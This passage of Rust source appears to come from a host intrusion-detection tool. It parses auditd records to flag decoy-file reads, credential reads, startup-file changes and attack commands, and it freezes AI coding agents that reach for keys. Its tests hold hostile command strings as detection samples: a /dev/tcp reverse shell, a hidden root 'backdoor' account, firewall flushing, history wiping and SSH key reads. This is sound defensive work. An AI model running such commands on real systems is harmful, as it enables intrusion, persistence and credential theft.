        let Some(id) = EID.captures(line).map(|c| c[1].to_string()) else {
            return vec![];
        };
        let mut out = vec![];
        if self.cur.as_deref() != Some(&id) {
            out.extend(self.finish());
            self.cur = Some(id);
        }
        if line.starts_with("type=EXECVE") {
            for c in ARG.captures_iter(line) {
                let i: usize = c[1].parse().unwrap_or(0);
                self.args.entry(i).or_default().push_str(&decode(&c[2]));
            }
        } else if line.starts_with("type=SYSCALL") || line.starts_with("type=CWD") {
            let l = line.replace(" ppid=", " parent=");
            for c in KV.captures_iter(&l) {
                let k: &'static str = match &c[1] {
                    "auid" => "auid",
                    "uid" => "uid",
                    "exe" => "exe",
                    "cwd" => "cwd",
                    "pid" => "pid",
                    "key" => "key",
                    "comm" => "comm",
                    "euid" => "euid",
                    "tty" => "tty",
                    "parent" => "parent",
                    "pahara_ctr" => "container",
                    "ses" => "ses",
                    "arch" => "arch",
                    "syscall" => "syscall",
                    "a1" => "a1",
                    "a2" => "a2",
                    "pahara_agent" => "agent",
                    "pahara_agent_pid" => "agent_pid",
                    "pahara_agent_cwd" => "agent_cwd",
                    _ => "success",
                };
                // auditd hex-encodes text fields with spaces or odd characters; numbers stay
                // numbers
                let v = if matches!(k, "cwd" | "exe" | "comm" | "agent_cwd") {
                    decode(&c[2])
                } else {
                    c[2].trim_matches('"').to_string()
                };
                self.ev.insert(k, v);
            }
        } else if line.starts_with("type=EOE") || line.starts_with("type=PROCTITLE") {
            // PROCTITLE is a syscall event's last record; not every auditd writes EOE
            out.extend(self.finish());
            self.cur = None;
        }
        out
    }

    fn name(&self, uid: Option<&String>) -> String {
        match uid.and_then(|u| u.parse::<u32>().ok()) {
            None | Some(4_294_967_295) => "?".into(),
            Some(u) => self.users.get(&u).cloned().unwrap_or_else(|| u.to_string()),
        }
    }

    fn finish(&mut self) -> Vec<Find> {
        let ev = std::mem::take(&mut self.ev);
        let args: Vec<String> = std::mem::take(&mut self.args).into_values().collect();
        let pid = ev.get("pid").and_then(|p| p.parse().ok());
        let parent = ev.get("parent").and_then(|p| p.parse().ok());
        let key = ev.get("key").map(String::as_str).unwrap_or("");
        // no login uid: started by a service or timer
        let who = match ev.get("auid").map(String::as_str) {
            None | Some("4294967295") | Some("-1") => {
                format!("a service or timer (as {})", self.name(ev.get("uid")))
            }
            _ => format!(
                "{} (as {})",
                self.name(ev.get("auid")),
                self.name(ev.get("uid"))
            ),
        };
        let in_container = ev.get("container").is_some_and(|c| !c.is_empty());
        // an agent account's every command is an agent's, wherever it runs
        let account_home = self.agent_users.get(&self.name(ev.get("uid"))).cloned();
        let agent = ev
            .get("agent")
            .filter(|a| !a.is_empty())
            .cloned()
            .or_else(|| {
                account_home
                    .as_ref()
                    .map(|_| format!("account {}", self.name(ev.get("uid"))))
            });
        let agent_pid: u32 = ev
            .get("agent_pid")
            .and_then(|p| p.parse().ok())
            .unwrap_or(0);
        let who = format!(
            "{who}{}{}",
            self.inside(ev.get("container")),
            agent
                .as_ref()
                .map(|t| format!(", agent {t}"))
                .unwrap_or_default()
        );
        let exe = ev.get("exe").cloned().unwrap_or_default();
        let cwd = ev.get("cwd").cloned().unwrap_or_else(|| "?".into());
        if let Some(path) = self.decoys.get(key) {
            // `sudo ls -l` in a decoy's folder looks up its labels: not a break-in, nothing was read
            if names_only(&ev) {
                return vec![note(
                    if agent.is_some() { "agent" } else { "decoy" },
                    format!("decoy listed, not opened: {path} by {exe}, user {who}"),
                )];
            }
            // respond only on root-level proof: a decoy is root-only, so a successful read needs
            // root, and a tty means a live session rather than a job
            let tty = ev.get("tty").map(String::as_str).unwrap_or("(none)");
            let interactive = !tty.is_empty() && tty != "(none)";
            let reader: Option<u32> = ev.get("uid").and_then(|u| u.parse().ok());
            let euid: Option<u32> = ev.get("euid").and_then(|u| u.parse().ok());
            let owner = self.decoy_owner.get(key).copied().unwrap_or(0);
            // no exception for pahara itself: install writes decoys without reading them and
            // removal unwatches them first, so a read by pahara is someone running it against a
            // decoy
            if ev.get("success").map(String::as_str) == Some("no") {
                return vec![alert(
                    "decoy",
                    format!(
                        "someone tried to open a decoy file: {path} by {exe}, user {who}, tty {tty}; refused by permissions"
                    ),
                )];
            }
            // an agent opening a decoy: a search that sweeps folders gets an alert, a targeted
            // read stops it
            if let Some(tool) = agent {
                use super::agents::Verdict;
                let verdict = if walks_folders(&exe) {
                    Verdict::Alert(format!("a search opened a decoy file ({path})"))
                } else {
                    Verdict::Freeze(format!("opened a decoy file ({path})"))
                };
                return vec![Find::Agent {
                    tool,
                    agent_pid,
                    pid,
                    text: format!("{who} in {cwd}: {exe} opened {path}"),
                    verdict: Some(verdict),
                    guesses: false,
                }];
            }
            if owner != 0 && reader == Some(owner) {
                return vec![alert(
                    "decoy",
                    format!(
                        "the owner of a home-folder decoy opened it: {path} by {exe}, user {who} (an intruder in that account, or the user)"
                    ),
                )];
            }
            // only root can read a decoy as created (0600 in a root- or owner-only dir); a read by
            // another account means permissions were loosened, which users can arrange between
            // themselves
            if euid != Some(0) {
                return vec![alert(
                    "decoy",
                    format!(
                        "decoy file read by a non-root account (its permissions must have been changed): {path} by {exe}, user {who}, tty {tty}"
                    ),
                )];
            }
            if self.decoy_ignore.contains(&exe) {
                return vec![if interactive {
                    alert(
                        "decoy",
                        format!(
                            "decoy file read by an allowed backup/scanner program in a live session: {path} by {exe}, user {who}, tty {tty}"
                        ),
                    )
                } else {
                    note(
                        "decoy",
                        format!("decoy read by backup/scanner {exe} (scheduled): {path}"),
                    )
                }];
            }
            if !interactive {
                return vec![alert(
                    "decoy",
                    format!(
                        "DECOY FILE OPENED by a program with no terminal (a service, job or remote command): {path} by {exe}, user {who}"
                    ),
                )];
            }
            // searching or copying a whole dir as root (`sudo grep -r`, `tar`, `cp -a`) opens
            // decoys too, and admins do that: alert, no response
            if walks_folders(&exe) {
                return vec![alert(
                    "decoy",
                    format!(
                        "DECOY FILE READ by a search or copy tool in a live root session (sudo grep -r, tar, cp...? if that wasn't you, it is a break-in): {path} by {exe}, user {who}, tty {tty}"
                    ),
                )];
            }
            return vec![Find::High {
                kind: "decoy",
                pid,
                parent,
                exe: exe.clone(),
                text: format!("DECOY FILE OPENED: {path} by {exe}, user {who}, tty {tty}"),
            }];
        }
        let cred = key.starts_with(crate::homes::CRED);
        if cred || key.starts_with(crate::homes::START) {
            if !self.home_files.contains_key(key)
                && let Some(m) = &self.home_map
                && self
                    .home_map_read
                    .is_none_or(|t| t.elapsed() > std::time::Duration::from_secs(60))
            {
                self.home_files = crate::homes::read_map(m)
                    .into_iter()
                    .map(|(k, _, p)| (k, p))
                    .collect();
                self.home_map_read = Some(std::time::Instant::now());
            }
            let path = self
                .home_files
                .get(key)
                .cloned()
                .unwrap_or_else(|| "a watched file in a home folder".into());
            let tty = ev.get("tty").map(String::as_str).unwrap_or("(none)");
            let at_terminal = !tty.is_empty() && tty != "(none)";
            if cred {
                if crate::homes::expected_reader(&path, &exe)
                    || self.credential_readers.contains(&exe)
                {
                    return vec![];
                }
                if names_only(&ev) {
                    // pahara's own audit lists every folder on the disk each night
                    if self.self_exe.as_deref() == Some(exe.as_str()) {
                        return vec![];
                    }
                    return vec![note(
                        if agent.is_some() { "agent" } else { "command" },
                        format!("credentials listed, not opened: {path} by {exe}, user {who}"),
                    )];
                }
                if let Some(tool) = agent {
                    return vec![Find::Agent {
                        tool,
                        agent_pid,
                        pid,
                        text: format!("{who} in {cwd}: {exe} read {path}"),
                        verdict: Some(super::agents::Verdict::Freeze(format!(
                            "read credentials ({path})"
                        ))),
                        guesses: false,
                    }];
                }
                return vec![alert(
                    "attack",
                    format!(
                        "CREDENTIAL FILE READ by a program that has no reason to: {path} by {exe}, user {who}, tty {tty}"
                    ),
                )];
            }
            if let Some(tool) = agent {
                return vec![Find::Agent {
                    tool,
                    agent_pid,
                    pid,
                    text: format!("{who} in {cwd}: {exe} wrote {path}"),
                    verdict: Some(super::agents::Verdict::Freeze(format!(
                        "wrote to a startup file ({path})"
                    ))),
                    guesses: false,
                }];
            }
            let b = exe.rsplit('/').next().unwrap_or("");
            if [
                "dpkg", "apt", "apt-get", "rpm", "dnf", "pacman", "useradd", "usermod",
            ]
            .contains(&b)
            {
                return vec![note(
                    "change",
                    format!("startup file written by {b}: {path}"),
                )];
            }
            let owner_here = self.workstation
                && at_terminal
                && self.owners.contains(&self.name(ev.get("auid")))
                && !ev
                    .get("ses")
                    .is_some_and(|s| self.untrusted_ses.contains(s));
            if owner_here {
                return vec![note(
                    "change",
                    format!("(owner at their terminal) startup file changed: {path} by {exe}"),
                )];
            }
            return vec![if at_terminal {
                alert(
                    "change",
                    format!(
                        "startup file changed in a terminal: {path} by {exe}, user {who}, tty {tty}"
                    ),
                )
            } else {
                alert(
                    "attack",
                    format!(
                        "STARTUP FILE CHANGED by a program with no terminal (a script, job or service): {path} by {exe}, user {who}"
                    ),
                )
            }];
        }
        if key == "kmod" {
            let auid = ev.get("auid").map(String::as_str).unwrap_or("4294967295");
            return if auid == "4294967295" || auid == "-1" {
                vec![note(
                    "kernel",
                    format!(
                        "kernel module loaded or removed by a service (no login session) with {exe}"
                    ),
                )]
            } else {
                vec![alert(
                    "kernel",
                    format!("kernel module loaded or removed by {who} with {exe}"),
                )]
            };
        }
        if args.is_empty() {
            return vec![];
        }
        let cmd = args.join(" ");
        let mut why: Vec<String> = vec![];
        let mut high = false;
        // the kernel-reported exe decides; argv[0] is caller-chosen
        let euid = ev
            .get("euid")
            .or(ev.get("uid"))
            .map(String::as_str)
            .unwrap_or("");
        for (prog, from_exe) in [(exe.as_str(), true), (args[0].as_str(), false)] {
            if !prog.is_empty() && TOOL.is_match(prog) {
                let base = prog.rsplit('/').next().unwrap_or(prog).to_ascii_lowercase();
                if NETCAT.contains(&base.as_str()) && !NETCAT_BAD.is_match(&cmd) {
                    continue;
                }
                // only a known attack tool running as root triggers a response
                high |= from_exe && euid == "0" && HIGH_TOOLS.contains(&base.as_str());
                why.push(format!(
                    "attack tool ({base}{})",
                    if from_exe { "" } else { ", by its argv name" }
                ));
                break;
            }
        }
        // command text is never proof: alert only. Program rules match the program that actually
        // ran, not text inside another command; the real program's own exec is recorded too. Shell
        // tricks match the full text.
        let ran = ran_as(&exe, &args);
        for (rx, w, _) in PATTERNS.iter() {
            if *w == "network socket from a shell"
                && (!rx.is_match(&cmd) || LOCAL_SOCKET.is_match(&cmd))
            {
                continue;
            }
            let hit = if PROGRAM_RULES.contains(w) {
                ran.iter()
                    .any(|r| rx.find(r).is_some_and(|m| m.start() == 0))
            } else {
                rx.is_match(&cmd)
            };
            if hit {
                why.push(w.to_string());
            }
        }
        for (rx, w) in REDIRECTS.iter() {
            if rx.is_match(&cmd) && !why.iter().any(|x| x == w) {
                why.push(w.to_string());
            }
        }
        if why.iter().any(|w| w == "network socket from a shell")
            && why.iter().any(|w| w == "interactive shell redirect")
        {
            why.push("reverse shell".into());
        }
        let by_service = matches!(
            ev.get("auid").map(String::as_str),
            None | Some("4294967295") | Some("-1")
        );
        // a web or database service running a shell (PHP system(), Postgres COPY FROM PROGRAM):
        // the kernel-reported exe and uid decide; a login session (sudo -u, cron) doesn't count
        let base = |p: &str| p.rsplit('/').next().unwrap_or(p).to_string();
        let shell = SHELLS.contains(&base(&exe).as_str())
            || (base(&exe) == "busybox" && SHELLS.contains(&base(&args[0]).as_str()));
        if by_service
            && shell
            && !php_mail(&args)
            && [ev.get("uid"), ev.get("euid")]
                .into_iter()
                .any(|u| u.is_some() && self.service_users.contains(&self.name(u)))
        {
            why.push(SERVICE_SHELL.into());
        }
        // a service clearing out already-rotated logs is housekeeping; a person doing it, or
        // emptying a live log, still counts
        if by_service && why.iter().any(|w| w == "wiping logs") && ROTATED_LOG.is_match(&cmd) {
            why.retain(|w| w != "wiping logs");
        }
        why.dedup();
        if let Some(tool) = agent
            && !high
        {
            use super::agents::{Verdict, Workspace, judge};
            let start = ev
                .get("agent_cwd")
                .filter(|c| !c.is_empty())
                .unwrap_or(&cwd);
            let ws = match &account_home {
                Some(home) => Workspace {
                    root: home.clone(),
                    broad: false,
                    homes: self.homes.clone(),
                },
                None => Workspace::new(start, &self.homes),
            };
            let verdict = judge(&exe, &args, &cwd, &ws, self.self_exe.as_deref())
                .or_else(|| {
                    why.iter()
                        .find(|w| {
                            [
                                "reverse shell",
                                "turning off a defence",
                                "new admin account",
                            ]
                            .contains(&w.as_str())
                        })
                        .map(|w| Verdict::Freeze(w.clone()))
                })
                // being an agent never makes a serious guess quieter than it is for anyone else:
                // malware can call itself claude or set an agent's marker
                .or_else(|| {
                    why.iter()
                        .find(|w| serious(w))
                        .map(|w| Verdict::Alert(w.clone()))
                });
            let guessed = if why.is_empty() {
                String::new()
            } else {
                format!("   [{}]", why.join(", "))
            };
            return vec![Find::Agent {
                tool,
                agent_pid,
                pid,
                text: format!(
                    "{who} in {cwd}: {}{guessed}",
                    cmd.chars().take(300).collect::<String>()
                ),
                verdict,
                guesses: !why.is_empty(),
            }];
        }
        if why.is_empty() {
            return vec![];
        }
        let text = format!(
            "{who} in {cwd}: {}   [{}]",
            cmd.chars().take(400).collect::<String>(),
            why.join(", ")
        );
        // a workstation owner at their own terminal, in a session from a trusted login: guesses
        // about their commands go to the digest
        let tty = ev.get("tty").map(String::as_str).unwrap_or("(none)");
        let owner_at_terminal = self.workstation
            && !in_container
            && !tty.is_empty()
            && tty != "(none)"
            && self.owners.contains(&self.name(ev.get("auid")))
            && !ev
                .get("ses")
                .is_some_and(|s| self.untrusted_ses.contains(s));
        if owner_at_terminal && !high {
            return vec![note(
                "command",
                format!("(owner at their terminal) SUSPICIOUS COMMAND: {text}"),
            )];
        }
        if high {
            vec![Find::High {
                kind: "command",
                pid,
                parent,
                exe: exe.clone(),
                text: format!("ATTACK COMMAND: {text}"),
            }]
        } else if why
            .iter()
            .any(|w| serious(w) && !(in_container && CONTAINER_LOCAL.contains(&w.as_str())))
        {
            // never rate-limited so noise can't bury these
            vec![alert("attack", format!("SUSPICIOUS COMMAND: {text}"))]
        } else {
            vec![alert("command", format!("SUSPICIOUS COMMAND: {text}"))]
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn hex(s: &str) -> String {
        s.bytes().map(|b| format!("{b:02X}")).collect()
    }

    fn exec(w: &mut ExecWatch, n: u32, syscall: &str, execve: &str) -> Vec<Find> {
        let mut out = w.feed(&format!(
            "type=SYSCALL msg=audit(1.0:{n}): arch=c000003e syscall=59 success=yes {syscall}"
        ));
        if !execve.is_empty() {
            out.extend(w.feed(&format!("type=EXECVE msg=audit(1.0:{n}): {execve}")));
        }
        out.extend(w.feed(&format!("type=EOE msg=audit(1.0:{n}):")));
        out
    }

    /// EXECVE fields for a command line, one argument per word.
    fn argv(cmd: &str) -> String {
        let w: Vec<&str> = cmd.split_whitespace().collect();
        let mut out = format!("argc={}", w.len());
        for (i, a) in w.iter().enumerate() {
            out += &format!(" a{i}={}", hex(a));
        }
        out
    }

    fn high(f: &[Find]) -> bool {
        f.iter().any(|x| matches!(x, Find::High { .. }))
    }

    fn alerted(f: &[Find]) -> bool {
        f.iter().any(|x| matches!(x, Find::Alert { .. }))
    }

    #[test]
    fn agents_and_owners_at_their_terminal() {
        use super::super::agents::Verdict;
        let mut w = ExecWatch {
            homes: vec!["/home/hash".into(), "/root".into()],
            owners: vec!["hash".into()],
            workstation: true,
            ..Default::default()
        };
        w.users.insert(1000, "hash".into());
        let ws = hex("/home/hash/personal/pahara");
        let agent = format!(
            "pid=70 ppid=69 auid=4294967295 uid=1000 euid=1000 ses=4294967295 tty=(none) exe=\"/usr/bin/cat\" pahara_agent=claude pahara_agent_pid=60 pahara_agent_cwd={ws}"
        );
        let verdict = |f: &[Find]| match f {
            [Find::Agent { verdict, .. }] => verdict.clone(),
            _ => panic!("{f:?}"),
        };
        // reaching for a key: frozen
        let f = exec(
            &mut w,
            1,
            &agent,
            "argc=2 a0=\"cat\" a1=\"/home/hash/.ssh/id_ed25519\"",
        );
        assert!(matches!(verdict(&f), Some(Verdict::Freeze(_))), "{f:?}");
        // ordinary work: logged only
        let f = exec(
            &mut w,
            2,
            &agent.replace("/usr/bin/cat", "/usr/bin/cargo"),
            "argc=2 a0=\"cargo\" a1=\"test\"",
        );
        assert_eq!(verdict(&f), None, "{f:?}");
        // a guess that alerts for anyone else is only noted for an agent
        let f = exec(
            &mut w,
            3,
            &agent.replace("/usr/bin/cat", "/usr/bin/chmod"),
            &argv("chmod u+s target/debug/tool"),
        );
        assert!(
            matches!(
                &f[..],
                [Find::Agent {
                    verdict: None,
                    guesses: true,
                    ..
                }]
            ),
            "{f:?}"
        );
        // ...but a serious one is emailed: malware can call itself claude
        for (n, exe, args) in [
            (31, "/usr/bin/bash", "bash -c history -c"),
            (32, "/tmp/miner", "miner --donate-level 1"),
        ] {
            let f = exec(&mut w, n, &agent.replace("/usr/bin/cat", exe), &argv(args));
            assert!(
                matches!(verdict(&f), Some(Verdict::Alert(_))),
                "{args}: {f:?}"
            );
        }
        // a decoy: a search gets an alert, a read stops it
        w.decoys
            .insert("pahara-decoy-1".into(), "/home/hash/.aws/backup.csv".into());
        w.decoy_owner.insert("pahara-decoy-1".into(), 1000);
        let decoy = agent.replace("exe=", "key=\"pahara-decoy-1\" exe=");
        assert!(matches!(
            verdict(&exec(&mut w, 4, &decoy, "")),
            Some(Verdict::Freeze(_))
        ));
        let f = exec(
            &mut w,
            5,
            &decoy.replace("/usr/bin/cat", "/usr/bin/grep"),
            "",
        );
        assert!(matches!(verdict(&f), Some(Verdict::Alert(_))), "{f:?}");
        // the owner at their terminal on a workstation: a guess goes to the digest...
        let owner = "pid=80 auid=1000 uid=1000 euid=1000 ses=7 tty=pts1 exe=\"/usr/bin/rm\"";
        let args = "argc=2 a0=\"rm\" a1=\"/var/log/app/old.log\"";
        assert!(matches!(
            &exec(&mut w, 6, owner, args)[..],
            [Find::Note { .. }]
        ));
        // ...unless the session came from a login that wasn't an owner's key
        w.untrusted_ses.insert("7".into());
        assert!(alerted(&exec(&mut w, 7, owner, args)));
        // and never on a server
        w.untrusted_ses.clear();
        w.workstation = false;
        assert!(alerted(&exec(&mut w, 8, owner, args)));
        // an agent account: everything it runs is an agent's, untagged or not
        w.users.insert(1001, "agent".into());
        w.agent_users.insert("agent".into(), "/home/agent".into());
        let acct = "pid=90 auid=1001 uid=1001 euid=1001 ses=9 tty=pts2 exe=\"/usr/bin/cat\"";
        let f = exec(
            &mut w,
            9,
            acct,
            "argc=2 a0=\"cat\" a1=\"/home/hash/.ssh/id_ed25519\"",
        );
        assert!(matches!(verdict(&f), Some(Verdict::Freeze(_))), "{f:?}");
        let f = exec(
            &mut w,
            10,
            &acct.replace("/usr/bin/cat", "/usr/bin/rm"),
            "argc=2 a0=\"rm\" a1=\"/home/agent/.cache/x\"",
        );
        assert_eq!(verdict(&f), None, "{f:?}");
    }

    #[test]
    fn who_reads_credentials_and_writes_startup_files() {
        use super::super::agents::Verdict;
        let ck = format!("{}0123456789abcdef", crate::homes::CRED);
        let sk = format!("{}fedcba9876543210", crate::homes::START);
        let mut w = ExecWatch {
            homes: vec!["/home/hash".into()],
            owners: vec!["hash".into()],
            workstation: true,
            ..Default::default()
        };
        w.users.insert(1000, "hash".into());
        w.home_files
            .insert(ck.clone(), "/home/hash/.ssh/id_ed25519".into());
        w.home_files.insert(sk.clone(), "/home/hash/.bashrc".into());
        let rec = |key: &str, exe: &str, tty: &str| {
            format!(
                "pid=5 auid=1000 uid=1000 euid=1000 ses=3 tty={tty} key=\"{key}\" exe=\"{exe}\""
            )
        };
        // ssh reading its key: nothing; cat or python: an alert, even at a terminal
        assert!(exec(&mut w, 1, &rec(&ck, "/usr/bin/ssh", "pts0"), "").is_empty());
        assert!(alerted(&exec(
            &mut w,
            2,
            &rec(&ck, "/usr/bin/cat", "pts0"),
            ""
        )));
        assert!(alerted(&exec(
            &mut w,
            3,
            &rec(&ck, "/usr/bin/python3.12", "(none)"),
            ""
        )));
        // an allowed backup program
        w.credential_readers.push("/usr/bin/restic".into());
        assert!(exec(&mut w, 4, &rec(&ck, "/usr/bin/restic", "(none)"), "").is_empty());
        // an agent reading it, or writing .bashrc: frozen
        let agent = |key: &str, exe: &str| {
            format!(
                "{} pahara_agent=claude pahara_agent_pid=60",
                rec(key, exe, "(none)")
            )
        };
        for (n, key) in [(5, &ck), (6, &sk)] {
            let f = exec(&mut w, n, &agent(key, "/usr/bin/node"), "");
            assert!(
                matches!(
                    &f[..],
                    [Find::Agent {
                        verdict: Some(Verdict::Freeze(_)),
                        ..
                    }]
                ),
                "{f:?}"
            );
        }
        // .bashrc: the owner at a terminal on a workstation is a note; a script with no terminal alerts
        assert!(matches!(
            &exec(&mut w, 7, &rec(&sk, "/usr/bin/vim", "pts0"), "")[..],
            [Find::Note { .. }]
        ));
        let f = exec(&mut w, 8, &rec(&sk, "/usr/bin/bash", "(none)"), "");
        assert!(
            matches!(&f[..], [Find::Alert { cat: "attack", .. }]),
            "{f:?}"
        );
        // a key not in the map yet still counts
        let f = exec(
            &mut w,
            9,
            &rec(
                &format!("{}1111222233334444", crate::homes::CRED),
                "/usr/bin/cat",
                "pts0",
            ),
            "",
        );
        assert!(alerted(&f), "{f:?}");
    }

    #[test]
    fn listing_a_key_folder_is_not_reading_a_key() {
        use super::super::agents::Verdict;
        let ck = format!("{}0123456789abcdef", crate::homes::CRED);
        let mut w = ExecWatch {
            self_exe: Some("/usr/bin/pahara".into()),
            ..Default::default()
        };
        w.users.insert(1000, "hash".into());
        w.home_files
            .insert(ck.clone(), "/home/hash/.gnupg/private-keys-v1.d".into());
        let mut n = 0;
        let mut call = |arch: &str, nr: i64, a1: &str, a2: &str, exe: &str, agent: bool| {
            n += 1;
            let mut out = w.feed(&format!(
                "type=SYSCALL msg=audit(1.0:{n}): arch={arch} syscall={nr} success=yes exit=3 a0=ffffff9c a1={a1} a2={a2} a3=0 items=1 ppid=4 pid=5 auid=1000 uid=1000 euid=1000 tty=(none) ses=3 comm=\"x\" exe=\"{exe}\" key=\"{ck}\"{}",
                if agent { " pahara_agent=claude pahara_agent_pid=4 pahara_agent_cwd=\"/home/hash\"" } else { "" }
            ));
            out.extend(w.feed(&format!("type=EOE msg=audit(1.0:{n}):")));
            out
        };
        let dir = format!(
            "{:x}",
            libc::O_DIRECTORY | libc::O_CLOEXEC | libc::O_NONBLOCK
        );
        let plain = format!("{:x}", libc::O_CLOEXEC);
        let ptr = "7ffd1c2a3b40";
        let noted = |f: &[Find], c: &str| matches!(f, [Find::Note { cat, text }] if *cat == c && text.contains("listed, not opened"));
        let rg = "/usr/lib/code-server/rg";
        // listing: a search tool's note, an agent's note (no freeze), nothing for pahara's own audit
        assert!(noted(
            &call(NATIVE_ARCH, libc::SYS_openat, ptr, &dir, rg, false),
            "command"
        ));
        assert!(noted(
            &call(NATIVE_ARCH, libc::SYS_openat, ptr, &dir, "/x/claude", true),
            "agent"
        ));
        assert!(
            call(
                NATIVE_ARCH,
                libc::SYS_openat,
                ptr,
                &dir,
                "/usr/bin/pahara",
                false
            )
            .is_empty()
        );
        // `ls -l`: labels of each key
        for nr in [
            libc::SYS_lgetxattr,
            libc::SYS_listxattr,
            libc::SYS_readlinkat,
        ] {
            assert!(noted(
                &call(NATIVE_ARCH, nr, ptr, "0", "/usr/bin/ls", false),
                "command"
            ));
        }
        // opening a key: an alert, a freeze for an agent, and no exception for pahara
        for exe in ["/usr/bin/cat", rg, "/usr/bin/pahara"] {
            let f = call(NATIVE_ARCH, libc::SYS_openat, ptr, &plain, exe, false);
            assert!(
                matches!(&f[..], [Find::Alert { cat: "attack", .. }]),
                "{exe}: {f:?}"
            );
        }
        let f = call(
            NATIVE_ARCH,
            libc::SYS_openat,
            ptr,
            &plain,
            "/x/claude",
            true,
        );
        assert!(
            matches!(
                &f[..],
                [Find::Agent {
                    verdict: Some(Verdict::Freeze(_)),
                    ..
                }]
            ),
            "{f:?}"
        );
        // not provably a listing, so a read: the flag in another argument or above the 32 bits the
        // kernel uses, openat2 (its flags aren't logged), another call set, a call pahara doesn't
        // know, or fields missing
        for (arch, nr, a1, a2) in [
            (NATIVE_ARCH, libc::SYS_openat, dir.as_str(), plain.as_str()),
            (NATIVE_ARCH, libc::SYS_openat, ptr, "1000000000000"),
            (NATIVE_ARCH, libc::SYS_openat, ptr, "zz"),
            (NATIVE_ARCH, libc::SYS_openat2, ptr, dir.as_str()),
            (NATIVE_ARCH, libc::SYS_execve, ptr, dir.as_str()),
            ("40000003", libc::SYS_openat, ptr, dir.as_str()),
            (NATIVE_ARCH, 99_999, ptr, dir.as_str()),
        ] {
            let f = call(arch, nr, a1, a2, rg, false);
            assert!(alerted(&f), "{arch} {nr} {a1} {a2}: {f:?}");
        }
    }

    #[test]
    fn listing_a_decoy_is_not_opening_it() {
        let mut w = ExecWatch::default();
        w.decoys
            .insert("pahara-decoy1".into(), "/root/.my.cnf.bak".into());
        let mut n = 0;
        // root at a terminal: the case that isolates the machine
        let mut call = |nr: i64, a2: &str, success: &str, extra: &str| {
            n += 1;
            let mut out = w.feed(&format!(
                "type=SYSCALL msg=audit(1.0:{n}): arch={NATIVE_ARCH} syscall={nr} success={success} a1=7ffd1c2a3b40 a2={a2} ppid=4 pid=5 auid=1000 uid=0 euid=0 tty=pts0 ses=3 exe=\"/usr/bin/x\" key=\"pahara-decoy1\"{extra}"
            ));
            out.extend(w.feed(&format!("type=EOE msg=audit(1.0:{n}):")));
            out
        };
        // `ls -l`: the labels exist or not, neither is an alert
        for (nr, success) in [
            (libc::SYS_listxattr, "yes"),
            (libc::SYS_lgetxattr, "no"),
            (libc::SYS_readlinkat, "no"),
        ] {
            let f = call(nr, "98", success, "");
            assert!(matches!(&f[..], [Find::Note { cat: "decoy", .. }]), "{f:?}");
        }
        // opening it still responds, also through a call whose flags aren't logged
        assert!(high(&call(libc::SYS_openat, "0", "yes", "")));
        assert!(high(&call(libc::SYS_openat2, "0", "yes", "")));
        // refused, or by an agent: as before
        assert!(alerted(&call(libc::SYS_openat, "0", "no", "")));
        let agent = " pahara_agent=claude pahara_agent_pid=4 pahara_agent_cwd=\"/root\"";
        let f = call(libc::SYS_openat, "0", "yes", agent);
        assert!(
            matches!(
                &f[..],
                [Find::Agent {
                    verdict: Some(super::super::agents::Verdict::Freeze(_)),
                    ..
                }]
            ),
            "{f:?}"
        );
    }

    #[test]
    fn attack_commands() {
        let mut w = ExecWatch::default();
        w.users.insert(1000, "hash".into());
        // known attack tool by real exe, as root: acts
        let f = exec(
            &mut w,
            1,
            "pid=66 auid=1000 uid=0 euid=0 exe=\"/tmp/mimikatz\"",
            "argc=1 a0=\"./mimikatz\"",
        );
        assert!(high(&f), "{f:?}");
        // same tool as a normal user: alert only
        let f = exec(
            &mut w,
            2,
            "pid=67 auid=1000 uid=1000 euid=1000 exe=\"/tmp/xmrig\"",
            "argc=1 a0=\"./xmrig\"",
        );
        assert!(alerted(&f) && !high(&f), "{f:?}");
        // harmless program with a spoofed argv[0], even as root: alert only
        let f = exec(
            &mut w,
            3,
            "pid=68 auid=1000 uid=0 euid=0 exe=\"/usr/bin/sleep\"",
            "argc=2 a0=\"xmrig\" a1=\"1\"",
        );
        assert!(alerted(&f) && !high(&f), "{f:?}");
        // reverse shell is command text: alert, no response
        let f = exec(
            &mut w,
            4,
            "pid=77 auid=1000 uid=1000 exe=\"/usr/bin/bash\"",
            &format!(
                "argc=3 a0=\"bash\" a1=\"-c\" a2={}",
                hex("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1")
            ),
        );
        assert!(alerted(&f) && !high(&f), "{f:?}");
        assert!(
            format!("{f:?}").contains("reverse shell")
                && format!("{f:?}").contains("hash (as hash)"),
            "{f:?}"
        );
        // ordinary redirects aren't an interactive shell (pam_motd, IDE/agent shells)
        for (n, cmd) in [
            (
                40,
                "sh -c -- /usr/bin/env -i PATH=/usr/local/sbin:/usr/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new",
            ),
            (
                41,
                "/bin/bash -c source /tmp/snap.sh 2>/dev/null || true && { builtin unalias -- which; } >/dev/null 2>&1 || true && grep -i x f >/dev/null 2>&1",
            ),
            (42, "bash -c ls > /tmp/out 2>&1"),
        ] {
            let f = exec(
                &mut w,
                n,
                "pid=78 auid=1000 uid=1000 exe=\"/usr/bin/bash\"",
                &format!("argc=1 a0={}", hex(cmd)),
            );
            assert!(f.is_empty(), "{cmd}: {f:?}");
        }
        // ufw flushing its own chains and pahara's undo timer aren't "defence off"; the real thing
        // still is
        for (n, cmd, flagged) in [
            (48, "iptables -F ufw-user-input", false),
            (49, "systemctl stop pahara-undo-firewall.timer", false),
            (50, "ufw --force disable", true),
            (51, "iptables -F", true),
            (52, "iptables -t nat -F INPUT", true),
            (53, "ip6tables -F", true),
            (54, "systemctl stop pahara-analyzer", true),
            (55, "nft flush ruleset", true),
        ] {
            let f = exec(
                &mut w,
                n,
                "pid=82 auid=4294967295 uid=0 exe=\"/usr/sbin/iptables\"",
                &format!("argc=1 a0={}", hex(cmd)),
            );
            assert_eq!(
                format!("{f:?}").contains("turning off a defence"),
                flagged,
                "{cmd}: {f:?}"
            );
            if flagged {
                assert!(
                    format!("{f:?}").contains("a service or timer (as "),
                    "{f:?}"
                );
            }
        }
        // container-tagged record: named, and a container's new account is rate-limited
        w.containers.insert("3f2a9c1be0d8".into(), "web1".into());
        let f = exec(
            &mut w,
            65,
            "pid=85 auid=4294967295 uid=0 exe=\"/usr/sbin/useradd\" pahara_ctr=3f2a9c1be0d8",
            &format!("argc=1 a0={}", hex("useradd -o -u 0 -M backdoor")),
        );
        assert!(
            matches!(&f[..], [Find::Alert { cat: "command", text }] if text.contains("inside container web1")),
            "{f:?}"
        );
